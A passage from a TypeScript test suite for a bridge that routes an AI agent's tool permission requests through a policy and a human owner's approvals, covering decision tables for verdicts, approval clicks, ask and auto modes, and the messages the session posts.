  ['Fickle', 'ask', true, 'ask', 'ask', 'edit'],
  ['Fickle', 'auto', true, 'auto', 'deny', 'edit-outside'],
  ['Fickle', 'auto', false, 'ask', 'ask', 'edit'],
  ['Unknown', 'ask', true, 'ask', 'deny', 'path-unresolvable'],
  ['Unknown', 'auto', true, 'auto', 'deny', 'path-unresolvable'],
  ['Unknown', 'auto', false, 'ask', 'deny', 'path-unresolvable'],
];

/** The rules whose denial is also told to the owner. */
const TOLD: readonly PolicyRule[] = ['protected-path', 'escalation-unavailable'];

describe('a permission request', () => {
  it('is judged only while a turn is in progress: elsewhere it is denied and neither the policy nor the owner is asked', () => {
    for (const example of EXAMPLE_NAMES) {
      const play = EXAMPLES[example]();
      const judgedBefore = play.judged.length;
      const before = play.state;
      const input = ask(requestOf('Read'));
      const effects = play.send(input);
      const permit = permitOf(effects);
      assert.equal(permit.callId, input.callId, example);
      const where = WHERE_JUDGED[example];
      if (where === 'judged') {
        assert.deepEqual(permit.decision, { allow: true }, example);
        assert.equal(play.judged.length, judgedBefore + 1, example);
        continue;
      }
      assert.equal(denial(permit), denyMessage({ why: where }), example);
      assert.equal(words(effects), 'permit:deny log:info', example);
      assert.deepEqual(permitLog(effects).fields, {
        callId: input.callId,
        tool: 'Read',
        kind: 'read',
        answer: 'deny',
        reason: where,
      });
      assert.equal(play.judged.length, judgedBefore, example);
      assert.equal(play.state, before, `${example}: nothing changes`);
    }
  });

  for (const [tool, mode, autoAvailable, judgedUnder, outcome, rule] of REQUESTS) {
    const machine = autoAvailable ? 'automatic mode available' : 'no automatic mode';
    it(`${tool} in mode ${mode}, ${machine}: judged under ${judgedUnder}, ${outcome} (${rule})`, () => {
      // `WebFetch` is asked about under both modes, so a request is open in the second state whatever the mode.
      for (const build of [running, (setup: Setup) => waiting(setup, 'WebFetch')]) {
        const play = build({ record: { mode }, autoAvailable });
        const judgedBefore = play.judged.length;
        const openBefore = play.state.approvals.length;
        const request = requestOf(tool);
        const input = ask(request);
        const effects = play.send(input);

        assert.deepEqual(
          play.judged.slice(judgedBefore).map((judgement) => [judgement.mode, judgement.request]),
          [[judgedUnder, request]],
        );
        if (outcome === 'ask') {
          // Nobody has answered: the owner is asked, and the request waits for it.
          assert.deepEqual(of(effects, 'permit'), []);
          assert.equal(play.state.approvals.length, openBefore + 1);
          const open = openApproval(play, openBefore);
          const offers: ApprovalChoice[] =
            judgedUnder === 'ask' && autoAvailable
              ? ['approve', 'deny', 'approve_auto']
              : ['approve', 'deny'];
          assert.deepEqual(open, {
            callId: input.callId,
            request,
            record: {
              id: open.record.id,
              sessionId: SESSION,
              requestId: request.id,
              subjectHash: sha256(approvalSubject(request)),
              summary: `${tool} summary`,
              offers,
              state: 'pending',
              createdAt: play.now,
            },
          });
          assert.match(open.record.id, new RegExp(`^${APPROVAL_ID_PREFIX}-\\d+$`));
          assert.deepEqual(effects.slice(0, 2), [
            { type: 'put_approval', record: open.record },
            {
              type: 'say',
              what: { kind: 'approval', approvalId: open.record.id },
              durable: false,
              mention: true,
              slot: { approval: open.record.id },
            },
          ]);
          assert.equal(play.stage, 'waiting_approval');
          continue;
        }

        const permit = permitOf(effects);
        assert.equal(permit.callId, input.callId);
        assert.equal(permit.subjectHash, undefined);
        assert.equal(play.state.approvals.length, openBefore);
        assert.deepEqual(of(effects, 'put_approval'), []);
        assert.deepEqual(permitLog(effects).fields, {
          callId: input.callId,
          tool,
          kind: request.kind,
          answer: outcome,
          rule,
        });
        if (outcome === 'allow') {
          assert.deepEqual(permit.decision, { allow: true });
          assert.equal(words(effects), 'permit:allow log:info');
        } else {
          assert.equal(denial(permit), denyMessage({ why: 'policy', rule }));
          const told = TOLD.includes(rule);
          assert.equal(
            words(effects),
            told ? 'permit:deny log:info say:policy_denied' : 'permit:deny log:info',
          );
          if (told) {
            assert.deepEqual(sayOf(effects, 'policy_denied'), {
              type: 'say',
              what: { kind: 'policy_denied', rule, tool },
              durable: false,
              mention: false,
            });
          }
        }
      }
    });
  }

  it('is denied on a verdict that is none of the three, and never allowed or asked for it', () => {
    const garbage: unknown[] = [
      undefined,
      null,
      'allow',
      {},
      { verdict: 'perhaps', rule: 'edit' },
      { verdict: 'ALLOW', rule: 'edit' },
      { verdict: true, rule: 'edit' },
      { verdict: ['allow'], rule: 'edit' },
    ];
    for (const answer of garbage) {
      const play = running();
      play.policy = () => untyped<Decision>(answer);
      const effects = play.send(ask(requestOf('Bash')));
      assert.equal(words(effects), 'permit:deny log:info', JSON.stringify(answer));
      assert.equal(play.stage, 'running');
    }
  });

  it('takes the rule of a verdict that names none for the rule of a request that could not be judged', () => {
    const unruly: unknown[] = [
      { verdict: 'deny' },
      { verdict: 'deny', rule: 7 },
      { verdict: 'deny', rule: null },
      { verdict: 'perhaps', rule: ['protected-path'] },
      'deny',
    ];
    for (const answer of unruly) {
      const play = running();
      play.policy = () => untyped<Decision>(answer);
      const effects = play.send(ask(requestOf('Bash')));
      const label = JSON.stringify(answer);
      assert.equal(
        denial(permitOf(effects)),
        denyMessage({ why: 'policy', rule: 'path-unresolvable' }),
        label,
      );
      assert.equal(permitLog(effects).fields?.rule, 'path-unresolvable', label);
    }
    // A rule that is named is the one that is told and logged, also with a verdict that is none.
    const named = running();
    named.policy = () => untyped<Decision>({ verdict: 'perhaps', rule: 'edit-outside' });
    const effects = named.send(ask(requestOf('Bash')));
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'policy', rule: 'edit-outside' }));
    assert.equal(permitLog(effects).fields?.rule, 'edit-outside');
  });

  it('tells the owner of a denial once per turn and rule', () => {
    const play = running();
    const told = (effects: SessionEffect[]): string[] =>
      of(effects, 'say').map((effect) =>
        effect.what.kind === 'policy_denied' ? effect.what.rule : effect.what.kind,
      );
    assert.deepEqual(told(play.send(ask(requestOf('Secret')))), ['protected-path']);
    assert.deepEqual(told(play.send(ask(requestOf('Secret')))), []);
    assert.deepEqual(told(play.send(ask(requestOf('Escape')))), ['escalation-unavailable']);
    assert.deepEqual(told(play.send(ask(requestOf('Escape')))), []);
    assert.deepEqual(told(play.send(ask(requestOf('Lost')))), []);
    // Every one of them was denied all the same.
    assert.equal(of(play.effects, 'permit').filter((permit) => !permit.decision.allow).length, 5);
    // The next turn tells again.
    play.play(text('done'), turnEnd('completed', { more: true }));
    assert.deepEqual(told(play.send(ask(requestOf('Secret')))), ['protected-path']);
  });

  it('begins the wait with the first open approval and not again with the second', () => {
    const play = running();
    play.pass(5 * MINUTE);
    const first = play.send(ask(requestOf('Bash')));
    assert.equal(words(first), 'put:pending say:approval stop:turn activity');
    assert.equal(play.state.turn?.waitingSince, play.now);
    const since = play.now;
    play.pass(MINUTE);
    const second = play.send(ask(requestOf('Edit')));
    assert.equal(words(second), 'put:pending say:approval');
    assert.equal(play.state.turn?.waitingSince, since);
    assert.deepEqual(
      play.state.approvals.map((open) => open.postedAt),
      [undefined, undefined],
    );
  });

  it('denies a request whose approval could get no id of its own, and one it cannot record', () => {
    const play = running();
    const ctx = { ...play.ctx(), newId: () => '' };
    const input = ask(requestOf('Bash'));
    const noId = reduce(play.state, input, ctx);
    assert.equal(words(noId.effects), 'permit:deny log:info');
    assert.equal(denial(permitOf(noId.effects)), denyMessage({ why: 'not_shown' }));
    assert.equal(noId.state, play.state);

    const twice = waiting();
    const taken = approvalId(twice);
    const sameId = reduce(twice.state, ask(requestOf('Edit')), { ...twice.ctx(), newId: () => taken });
    assert.equal(words(sameId.effects), 'permit:deny log:info');
    assert.equal(sameId.state.approvals.length, 1);
  });
});

// ----------------------------------------------------------------------------- a click on an approval

/**
 * The decision table of a click: the choice, whether the card offers it, what the policy says
 * when the request is judged again (`-`: it is not judged); then how the approval ends (`open`:
 * the click does not count) and the mode of the session afterwards.
 */
const CLICKS: readonly [
  choice: ApprovalChoice,
  offered: boolean,
  verdictNow: 'allow' | 'ask' | 'deny' | 'throws' | 'garbage' | '-',
  ends: Decided | 'open',
  modeAfter: Mode,
][] = [
  ['deny', true, '-', 'denied', 'ask'],
  ['approve', true, 'ask', 'approved', 'ask'],
  ['approve', true, 'allow', 'approved', 'ask'],
  ['approve', true, 'deny', 'denied', 'ask'],
  ['approve', true, 'throws', 'denied', 'ask'],
  ['approve', true, 'garbage', 'denied', 'ask'],
  ['approve_auto', true, 'ask', 'approved', 'auto'],
  ['approve_auto', true, 'allow', 'approved', 'auto'],
  ['approve_auto', true, 'deny', 'denied', 'auto'],
  ['approve_auto', true, 'throws', 'denied', 'auto'],
  ['approve_auto', false, '-', 'open', 'ask'],
];

describe('a click on an approval', () => {
  for (const [choice, offered, verdictNow, ends, modeAfter] of CLICKS) {
    const offer = offered ? 'offered' : 'not offered';
    it(`${choice}, ${offer}, the policy now says ${verdictNow}: ${ends}, mode ${modeAfter}`, () => {
      // An escalation is never offered together with the switch to automatic mode.
      const play = running();
      const request = requestOf('WebFetch', { escalation: !offered });
      play.send(ask(request));
      const open = openApproval(play);
      play.send(posted(open.record.id));
      assert.equal(open.record.offers.includes(choice), offered);
      play.policy = (): Decision => {
        if (verdictNow === 'throws') throw new Error('the policy cannot judge');
        if (verdictNow === 'garbage') return untyped<Decision>({ verdict: 'fine', rule: 'network' });
        return { verdict: verdictNow === '-' ? 'deny' : verdictNow, rule: 'network' };
      };
      const judgedBefore = play.judged.length;
      const stateBefore = play.state;
      const effects = play.send(click(open.record.id, choice));

      if (ends === 'open') {
        // Only the time of the owner's last input changes.
        assert.deepEqual(effects, []);
        assert.deepEqual(play.state, {
          ...stateBefore,
          record: { ...stateBefore.record, activeAt: play.now },
        });
        assert.equal(play.judged.length, judgedBefore);
        return;
      }
      const judgedNow = play.judged.slice(judgedBefore);
      if (verdictNow === '-') assert.deepEqual(judgedNow, []);
      else
        assert.deepEqual(judgedNow[0], {
          mode: 'ask',
          request,
          verdict: verdictNow === 'throws' ? 'threw' : verdictNow,
        });

      const stored = only(of(effects, 'put_approval'), 'record stored');
      assert.equal(stored.record.state, ends);
      const permit = permitOf(effects);
      const outcome = only(of(effects, 'approval_outcome'), 'outcome');
      assert.equal(permit.callId, open.callId);
      if (ends === 'approved') {
        assert.deepEqual(permit.decision, { allow: true });
        assert.equal(permit.subjectHash, sha256(approvalSubject(request)));
        assert.equal(outcome.rule, undefined);
        // The owner decided: the record names no rule, whatever rule the policy agreed by.
        assert.equal('rule' in stored.record, false);
        assert.deepEqual(of(effects, 'say'), []);
      } else if (verdictNow === '-') {
        assert.equal(denial(permit), denyMessage({ why: 'denied' }));
        assert.equal(outcome.rule, undefined);
        assert.equal('rule' in stored.record, false);
        assert.deepEqual(of(effects, 'say'), []);
      } else {
        // The owner approved and the policy refused: the agent and the owner are told that, and
        // the record names the rule.
        const rule: PolicyRule = verdictNow === 'throws' ? 'path-unresolvable' : 'network';
        assert.equal(denial(permit), denyMessage({ why: 'policy', rule }));
        assert.equal(outcome.rule, rule);
        assert.equal(stored.record.rule, rule);
        assert.deepEqual(of(effects, 'say'), [
          {
            type: 'say',
            what: { kind: 'policy_denied', rule, tool: 'WebFetch' },
            durable: false,
            mention: false,
          },
        ]);
      }
      assert.equal(play.state.record.mode, modeAfter);
      assert.equal(play.stage, 'running');
      assert.deepEqual(
        of(effects, 'agent_set_mode'),
        modeAfter === 'auto' ? [{ type: 'agent_set_mode', mode: 'auto' }] : [],
      );
    });
  }

  it('counts only for an approval that is open, and only once', () => {
    const play = waiting();
    const id = approvalId(play);
    assert.deepEqual(play.send(click('apr-unknown', 'approve')), []);
    assert.deepEqual(play.send(click(id, untyped<ApprovalChoice>('constructor'))), []);
    assert.deepEqual(play.send(click(id, untyped<ApprovalChoice>(undefined))), []);
    assert.equal(play.state.approvals.length, 1);
    assert.equal(words(play.send(click(id, 'approve'))), 'decide:approved start:turn activity start:tick');
    assert.deepEqual(play.send(click(id, 'approve')), []);
    assert.deepEqual(play.send(click(id, 'deny')), []);
    assert.equal(of(play.effects, 'permit').length, 1);
  });

  it('judges under ask on a machine without automatic mode, whatever the record says', () => {
    const play = waiting({ record: { mode: 'auto' }, autoAvailable: false });
    const before = play.judged.length;
    play.send(click(approvalId(play), 'approve'));
    assert.deepEqual(
      play.judged.slice(before).map((judgement) => judgement.mode),
      ['ask'],
    );
  });
});

// ----------------------------------------------------------------------------- the mode

/**
 * The decision table of `set_mode`: the mode of the record, the mode asked for, whether automatic
 * mode is available and whether the switch is announced; then what is said and the mode afterwards.
 */
const SWITCHES: readonly [
  from: Mode,
  to: Mode,
  autoAvailable: boolean,
  announce: boolean,
  said: Saying['kind'] | '-',
  after: Mode,
][] = [
  ['ask', 'auto', true, true, 'mode_changed', 'auto'],
  ['ask', 'auto', true, false, '-', 'auto'],
  ['ask', 'auto', false, true, 'auto_unavailable', 'ask'],
  ['ask', 'auto', false, false, 'auto_unavailable', 'ask'],
  ['auto', 'auto', true, true, 'mode_is', 'auto'],
  ['auto', 'auto', true, false, '-', 'auto'],
  ['auto', 'auto', false, true, 'auto_unavailable', 'auto'],
  ['ask', 'ask', true, true, 'mode_is', 'ask'],
  ['ask', 'ask', false, false, '-', 'ask'],
  ['auto', 'ask', true, true, 'mode_changed', 'ask'],
  ['auto', 'ask', true, false, '-', 'ask'],
  ['auto', 'ask', false, true, 'mode_changed', 'ask'],
];

describe('set_mode', () => {
  for (const [from, to, autoAvailable, announce, saidKind, after] of SWITCHES) {
    const machine = autoAvailable ? 'automatic mode available' : 'no automatic mode';
    const loud = announce ? 'announced' : 'silent';
    it(`${from} to ${to}, ${machine}, ${loud}: says ${saidKind}, mode ${after}`, () => {
      const play = running({ record: { mode: from }, autoAvailable });
      const effects = play.send(setMode(to, announce));
      assert.deepEqual(
        of(effects, 'say').map((effect) => effect.what.kind),
        saidKind === '-' ? [] : [saidKind],
      );
      for (const effect of of(effects, 'say'))
        assert.deepEqual([effect.durable, effect.mention], [false, false]);
      assert.equal(play.state.record.mode, after);
      const switched = from !== after;
      assert.equal(
        words(effects.filter((effect) => effect.type !== 'say')),
        switched ? 'agent_set_mode redraw_control activity' : '-',
      );
      if (switched)
        assert.deepEqual(of(effects, 'agent_set_mode'), [{ type: 'agent_set_mode', mode: after }]);
    });
  }

  it('does nothing for what is no mode', () => {
    const play = running();
    for (const mode of ['AUTO', '', undefined, null, 1]) {
      assert.deepEqual(play.send(setMode(untyped<Mode>(mode), true)), []);
    }
    assert.equal(play.state.record.mode, 'ask');
  });

  it('judges every open approval again on a switch to automatic, and none on a switch back', () => {
    const play = running();
    play.play(
      ask(requestOf('Bash')),
      ask(requestOf('WebFetch')),
      ask(requestOf('Fickle')),
      ask(requestOf('Unknown')),
    );
    // `Unknown` is denied at once: the judge throws for it. Three requests are open.
    assert.equal(play.state.approvals.length, 3);
    const [bash, web, fickle] = play.state.approvals;
    assert.ok(bash && web && fickle);
    const before = play.judged.length;
    const effects = play.send(setMode('auto', true));
    assert.equal(
      words(effects),
      'agent_set_mode redraw_control activity decide:allowed:unposted decide:denied:unposted say:mode_changed',
    );
    assert.deepEqual(
      play.judged.slice(before).map((judgement) => [judgement.mode, judgement.request, judgement.verdict]),
      [
        ['auto', bash.request, 'allow'],
        ['auto', web.request, 'ask'],
        ['auto', fickle.request, 'deny'],
      ],
    );
    assert.deepEqual(
      of(effects, 'permit').map((permit) => [permit.callId, permit.decision.allow, permit.subjectHash]),
      [
        [bash.callId, true, sha256(approvalSubject(bash.request))],
        [fickle.callId, false, undefined],
      ],
    );
    assert.equal(
      denial(of(effects, 'permit')[1] as Permit),
      denyMessage({ why: 'policy', rule: 'edit-outside' }),
    );
    assert.deepEqual(
      play.state.decidedEarly.map((early) => [early.id, early.state, early.rule]),
      [
        [bash.record.id, 'allowed', 'command-auto'],
        [fickle.record.id, 'denied', 'edit-outside'],
      ],
    );
    // The policy decided both: each record names the rule that did.
    assert.deepEqual(
      of(effects, 'put_approval').map((stored) => [
        stored.record.id,
        stored.record.state,
        stored.record.rule,
      ]),
      [
        [bash.record.id, 'allowed', 'command-auto'],
        [fickle.record.id, 'denied', 'edit-outside'],
      ],
    );
    // The one the policy still asks about stays open, and the wait goes on.
    assert.deepEqual(
      play.state.approvals.map((open) => open.callId),
      [web.callId],
    );
    assert.equal(play.stage, 'waiting_approval');

    const again = play.judged.length;
    assert.equal(
      words(play.send(setMode('ask', true))),
      'agent_set_mode redraw_control activity say:mode_changed',
    );
    assert.equal(play.judged.length, again);
    assert.equal(play.state.approvals.length, 1);
  });

  it('denies an approval the policy cannot judge under automatic mode', () => {
    const play = waiting();
    play.policy = () => {
      throw new Error('the policy cannot judge');
    };
    const effects = play.send(setMode('auto'));
    assert.equal(
      words(effects),
      'agent_set_mode redraw_control activity decide:denied start:turn activity start:tick',
    );
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'policy', rule: 'path-unresolvable' }));
    assert.equal(only(of(effects, 'approval_outcome'), 'outcome').rule, 'path-unresolvable');
    assert.equal(only(of(effects, 'put_approval'), 'record stored').record.rule, 'path-unresolvable');
  });

  it('tells the agent only while it is open, and redraws only what is shown', () => {
    const expected: Record<Example, string> = {
      dormant: '-',
      queued: 'redraw_control activity',
      opening: 'redraw_control activity',
      running: 'agent_set_mode redraw_control activity',
      waiting: 'agent_set_mode redraw_control activity',
      idle: 'agent_set_mode redraw_control',
      closing: 'redraw_control',
      stopping: 'redraw_control activity',
      failed: 'redraw_control',
    };
    const actual: Record<string, string> = {};
    for (const example of EXAMPLE_NAMES) {
      const play = EXAMPLES[example]();
      // `WebFetch` is asked about in both modes, so no approval is decided by the switch.
      if (example === 'waiting') play.policy = () => ({ verdict: 'ask', rule: 'network' });
      actual[example] = words(play.send(setMode('auto')));
      assert.equal(play.state.record.mode, 'auto', example);
    }
    assert.deepEqual(actual, expected);
  });

  it('forgets when the mode before took effect, and remembers what the agent reports for the new one', () => {
    const play = running();
    play.send({ type: 'mode_applied', when: 'next_turn' });
    assert.equal(play.state.modeApplies, 'next_turn');
    assert.deepEqual(play.state.controlDrawn, { mode: 'ask', applies: 'next_turn' });
    play.send(setMode('auto'));
    assert.equal(play.state.modeApplies, undefined);
    assert.deepEqual(play.state.controlDrawn, { mode: 'auto' });
    // `now` shows nothing the card does not show already.
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'now' }), []);
    assert.equal(play.state.modeApplies, 'now');
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'next_turn' }), [{ type: 'redraw_control' }]);
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'next_turn' }), []);
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'now' }), [{ type: 'redraw_control' }]);
    assert.deepEqual(play.send({ type: 'mode_applied', when: untyped<'now'>('soon') }), []);
    assert.equal(play.state.modeApplies, 'now');
  });
});

// ----------------------------------------------------------------------------- what is said

/**
 * Every message of a session: what makes the session say it, whether it is kept across a restart
 * until it is posted, and whether it mentions the owner.
 */
const SAID: readonly [
  kind: Saying['kind'],
  when: string,
  produce: () => SessionEffect[],
  durable: boolean,
  mention: boolean,
][] = [
  ['control', 'a session begins', () => dormant().send(begin()), false, false],
  [
    'approval',
    'the agent asks for something the owner decides',
    () => running().send(ask(requestOf('Bash'))),
    false,
    true,
  ],
  [
    'approval_reminder',
    'an approval has waited for the reminder time',
    () => {
      const play = waiting();
      play.pass(LIMITS.approvalReminderMs);
      return play.send(fire(`remind:${approvalId(play)}`));
    },
    false,
    true,
  ],
  [
    'approval_unshowable',
    'the card of an approval cannot be posted',
    () => {
      const play = running();
      play.send(ask(requestOf('Bash')));
      return play.send({ type: 'post_failed', slot: { approval: approvalId(play) } });
    },
    false,
    true,
  ],
  ['answer', 'a turn completes at once', () => running().play(text('done'), completed), true, false],
  [
    'answer',
    'a turn completes one millisecond before it counts as long',
    () => {
      const play = running();
      play.pass(LIMITS.mentionAfterMs - 1);
      return play.play(text('done'), completed);
    },
    true,
    false,
  ],
  [
    'answer',
    'a turn completes when it counts as long',
    () => {
      const play = running();
      play.pass(LIMITS.mentionAfterMs);
      return play.play(text('done'), completed);
    },
    true,
    true,
  ],
  [
    'answer',
    'a turn completes where every answer mentions the owner',
    () => running({ limits: { mentionAfterMs: 0 } }).play(text('done'), completed),
    true,
    true,
  ],
  [
    'no_answer',
    'a turn completes at once without having written anything',
    () => running().send(completed),
    true,
    false,
  ],
  [
    'no_answer',
    'a long turn completes without having written anything',
    () => {
      const play = running();
      play.pass(LIMITS.mentionAfterMs);
      return play.send(completed);
    },
    true,
    true,
  ],
  [
    'turn_failed',
    'a turn fails',
    () => running().send(turnEnd('failed', { error: { class: 'server', message: 'overloaded' } })),
    true,
    true,
  ],
  ['stopped', 'a turn the owner stopped has ended', () => stopping().send(ended), true, false],
  [
    'stopped',
    'a turn a shutdown stopped has ended',
    () => running().play(stop('shutdown'), ended),
    true,
    true,
  ],
  [
    'stopped',
    'a turn that ran out of time has ended',
    () => {
      const play = running();
      play.pass(LIMITS.turnTimeoutMs);
      return play.play(fire('turn'), ended);
    },
    true,
    true,
  ],
  [
    'stopped',
    'a turn whose approval expired has ended',
    () => {
      const play = waiting();
      play.pass(LIMITS.approvalTtlMs);
      return play.play(fire(`expire:${approvalId(play)}`), ended);
    },
    true,
    true,
  ],
  ['agent_died', 'the agent died and has ended', () => running().play(fatal(true), ended), true, true],
  [
    'open_failed',
    'the agent cannot be opened',
    () => opening().send({ type: 'open_failed', message: 'no such binary' }),
    true,
    true,
  ],
  [
    'cannot_continue',
    'a reply in a conversation that is lost',
    () => failed().send(reply('m-2')),
    false,
    false,
  ],
  ['fresh_start', 'the owner starts afresh', () => idle().send(fresh), false, false],
  ['busy', 'the owner starts afresh while a turn runs', () => running().send(fresh), false, false],
  ['nothing_running', 'the owner stops what is not running', () => idle().send(stop('owner')), false, false],
  [
    'mode_changed',
    'the owner switches the mode with the command',
    () => running().send(setMode('auto', true)),
    false,
    false,
  ],
  [
    'mode_is',
    'the owner asks for the mode the session has',
    () => running().send(setMode('ask', true)),
    false,
    false,
  ],
  [
    'auto_unavailable',
    'the owner asks for automatic mode where there is none',
    () => running({ autoAvailable: false }).send(setMode('auto')),
    false,
    false,
  ],
  [
    'daily_cap',
    'a message on a day whose cap is used up',
    () => {
      const play = idle();
      play.tokensToday = LIMITS.dailyTokenCap;
      return play.send(reply('m-2'));
    },
    false,
    false,
  ],
  [
    'daily_cap',
    'the agent has opened for a queued task on a day whose cap is used up',
    () => {
      const play = opening();
      play.tokensToday = LIMITS.dailyTokenCap;
      return play.send(opened);
    },
    true,
    true,
  ],
  [
    'retracted',
    'the owner takes a waiting message back',
    () => queued().send({ type: 'retract', messageId: 'm-1' }),
    false,
    false,
  ],
  [
    'send_again',
    'a message did not reach the agent',
    () => running().send({ type: 'send_failed', id: 'm-1' }),
    false,
    false,
  ],
  [
    'offline_gap',
    'the machine was away during a turn',
    () => running().send({ type: 'wake', awayMs: MINUTE }),
    false,
    false,
  ],
  [
    'policy_denied',
    'the policy refuses a protected path',
    () => running().send(ask(requestOf('Secret'))),
    false,
    false,
  ],
];

/** Every saying by name: a saying added to the contract has to be added here, and to `SAID`. */
const SAYINGS: Readonly<Record<Saying['kind'], true>> = {
  control: true,
  approval: true,
  approval_reminder: true,
  approval_unshowable: true,
  answer: true,
  no_answer: true,
  turn_failed: true,
  stopped: true,
  agent_died: true,
  open_failed: true,
  cannot_continue: true,
  fresh_start: true,
  busy: true,
  nothing_running: true,
  mode_changed: true,
  mode_is: true,
  auto_unavailable: true,
  daily_cap: true,
  retracted: true,
  send_again: true,
  offline_gap: true,
  policy_denied: true,
};

describe('what a session says', () => {
  for (const [kind, when, produce, durable, mention] of SAID) {
    const kept = durable ? 'kept across a restart' : 'not kept across a restart';
    const pinged = mention ? 'mentions the owner' : 'mentions nobody';
    it(`${kind}, when ${when}: ${kept}, ${pinged}`, () => {
      const effect = sayOf(produce(), kind);
      assert.equal(effect.durable, durable);
      assert.equal(effect.mention, mention);
    });
  }

  it('covers every saying', () => {
    assert.deepEqual([...new Set(SAID.map((row) => row[0]))].sort(), Object.keys(SAYINGS).sort());
  });

  it('asks for the place of the control card and of an approval card, and of nothing else', () => {
    for (const [kind, when, produce] of SAID) {
      const effect = sayOf(produce(), kind);
      const slot =
        kind === 'control'
          ? 'control'
          : effect.what.kind === 'approval'
            ? { approval: effect.what.approvalId }
            : undefined;
      assert.deepEqual(effect.slot, slot, `${kind} when ${when}`);
      assert.equal('slot' in effect, slot !== undefined, `${kind} when ${when}`);
    }
  });

  it('says the answer as the agent wrote it, and what is missing from its start', () => {
    const play = running();
    play.play(
      text('I will look.'),
      agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read a.ts' }),
      agent({ type: 'step', id: 'tool-1', phase: 'end', label: 'Read a.ts' }),
      text('First part.'),
      text('  Second part, <@U0000000009> as written.  '),
    );
    const effects = play.send(completed);
    assert.deepEqual(sayOf(effects, 'answer').what, {
      kind: 'answer',
      text: 'First part.\n\n  Second part, <@U0000000009> as written.  ',
      dropped: 0,
    });
  });

  it('says how much of an answer that was too long to keep is missing from its start', () => {
    const play = running();
    play.send(text('a'.repeat(ANSWER_KEPT + 100)));
    const what = sayOf(play.send(completed), 'answer').what;
    assert.equal(what.dropped, 100);
    assert.equal(what.text.length, ANSWER_KEPT);
  });

  it('says why a turn did not complete: the class of the error, and without one what the outcome says', () => {
    const rows: [SessionInput, Saying][] = [
      [
        turnEnd('failed', { error: { class: 'credentials', message: 'no access' } }),
        { kind: 'turn_failed', errorClass: 'credentials', message: 'no access' },
      ],
      [
        turnEnd('failed', { error: { class: 'throttled', message: 'slow down' } }),
        { kind: 'turn_failed', errorClass: 'throttled', message: 'slow down' },
      ],
      [
        turnEnd('limit', { error: { class: 'network', message: 'unreachable' } }),
        { kind: 'turn_failed', errorClass: 'network', message: 'unreachable' },
      ],
      [turnEnd('failed'), { kind: 'turn_failed', errorClass: 'unknown', message: '' }],
      [turnEnd('interrupted'), { kind: 'turn_failed', errorClass: 'interrupted', message: '' }],
      [turnEnd('limit'), { kind: 'turn_failed', errorClass: 'limit', message: '' }],
      [
        turnEnd('failed', { error: untyped({ class: 'meltdown', message: 'something else' }) }),
        { kind: 'turn_failed', errorClass: 'unknown', message: 'something else' },
      ],
      [
        turnEnd('interrupted', { error: untyped({ class: 7, message: 9 }) }),
        { kind: 'turn_failed', errorClass: 'interrupted', message: '' },
      ],
      [turnEnd(untyped('exploded')), { kind: 'turn_failed', errorClass: 'unknown', message: '' }],
    ];
    for (const [input, what] of rows) {
      const play = running();
      play.send(text('half an answer'));
      const effects = play.send(input);
      assert.deepEqual(
        of(effects, 'say').map((effect) => effect.what),
        [what],
      );
      assert.equal(play.stage, 'idle');
    }
  });
});

// ----------------------------------------------------------------------------- the end of the activity message

/** Every way the activity message ends: with the numbers of a turn (its outcome), or with how the wait ended. */
const ENDS: readonly [when: string, produce: () => Play, how: string][] = [
  ['the owner stops a queued session', () => played(queued(), stop('owner')), 'ended cancelled'],
  [
    'the owner takes the only message of a queued session back',
    () => played(queued(), { type: 'retract', messageId: 'm-1' }),
    'ended cancelled',
  ],
  ['a shutdown stops a queued session', () => played(queued(), stop('shutdown')), 'ended interrupted'],
  ['the thread of a queued session is gone', () => played(queued(), threadGone), 'ended interrupted'],
  [
    'the agent opens after the owner took every message back',
    () => played(opening(), { type: 'retract', messageId: 'm-1' }, opened),
    'ended cancelled',
  ],
  [
    'the agent opens after the owner stopped the session',
    () => played(opening(), stop('owner'), opened),
    'ended cancelled',
  ],
  [
    'the agent opens after a shutdown began',
    () => played(opening(), stop('shutdown'), opened),
    'ended interrupted',
  ],
  [
    'the agent opens after the thread was gone',
    () => played(opening(), threadGone, opened),
    'ended interrupted',
  ],
  // Not `interrupted`: the card for that says that a restart of the bridge cut the turn.
  [
    'the agent opens on a day whose cap is used up',
    () => {
      const play = opening();
      play.tokensToday = LIMITS.dailyTokenCap;
      return played(play, opened);
    },
    'ended cancelled',
  ],
  [
    'the agent cannot be opened',
    () => played(opening(), { type: 'open_failed', message: 'no such binary' }),
    'ended failed',
  ],
  [
    'the agent cannot be opened after the owner stopped the session',
    () => played(opening(), stop('owner'), { type: 'open_failed', message: 'no such binary' }),
    'ended cancelled',
  ],
  [
    'the agent cannot be opened after a shutdown began',
    () => played(opening(), stop('shutdown'), { type: 'open_failed', message: 'no such binary' }),
    'ended interrupted',
  ],
  ['a turn completes', () => played(running(), completed), 'finished completed'],
  ['a turn fails', () => played(running(), turnEnd('failed')), 'finished failed'],
  ['a turn reaches a limit of the agent', () => played(running(), turnEnd('limit')), 'finished limit'],
  ['a turn is interrupted', () => played(running(), turnEnd('interrupted')), 'finished interrupted'],
  [
    'a turn that is being stopped ends',
    () => played(stopping(), turnEnd('interrupted')),
    'finished interrupted',
  ],
  [
    'a turn that is being stopped completes all the same',
    () => played(stopping(), completed),
    'finished completed',
  ],
  ['the agent dies during a turn', () => played(running(), fatal(true)), 'finished failed'],
  ['the agent ends during a turn', () => played(running(), ended), 'finished interrupted'],
  ['the agent ends while its turn is being stopped', () => played(stopping(), ended), 'finished interrupted'],
];

/** `play` after `inputs`. */
function played(play: Play, ...inputs: SessionInput[]): Play {
  play.play(...inputs);
  return play;
}

describe('the end of the activity message', () => {
  for (const [when, produce, how] of ENDS) {
    it(`${when}: ${how}`, () => {
      const play = produce();
      const last = play.steps.at(-1);
      assert.ok(last);
      const done = only(of(last.effects, 'activity_done'), 'end of the activity message');
      const actual =
        done.finished === undefined ? `ended ${done.ended}` : `finished ${done.finished.outcome}`;
      assert.equal(actual, how);
      assert.equal('finished' in done, done.finished !== undefined);
      assert.equal('ended' in done, done.ended !== undefined);
      // Finished means: its last state, the tick stopped, and its place forgotten.
      assert.deepEqual(last.effects[last.effects.indexOf(done) + 1], {
        type: 'timer',
        name: 'tick',
        ms: null,
      });
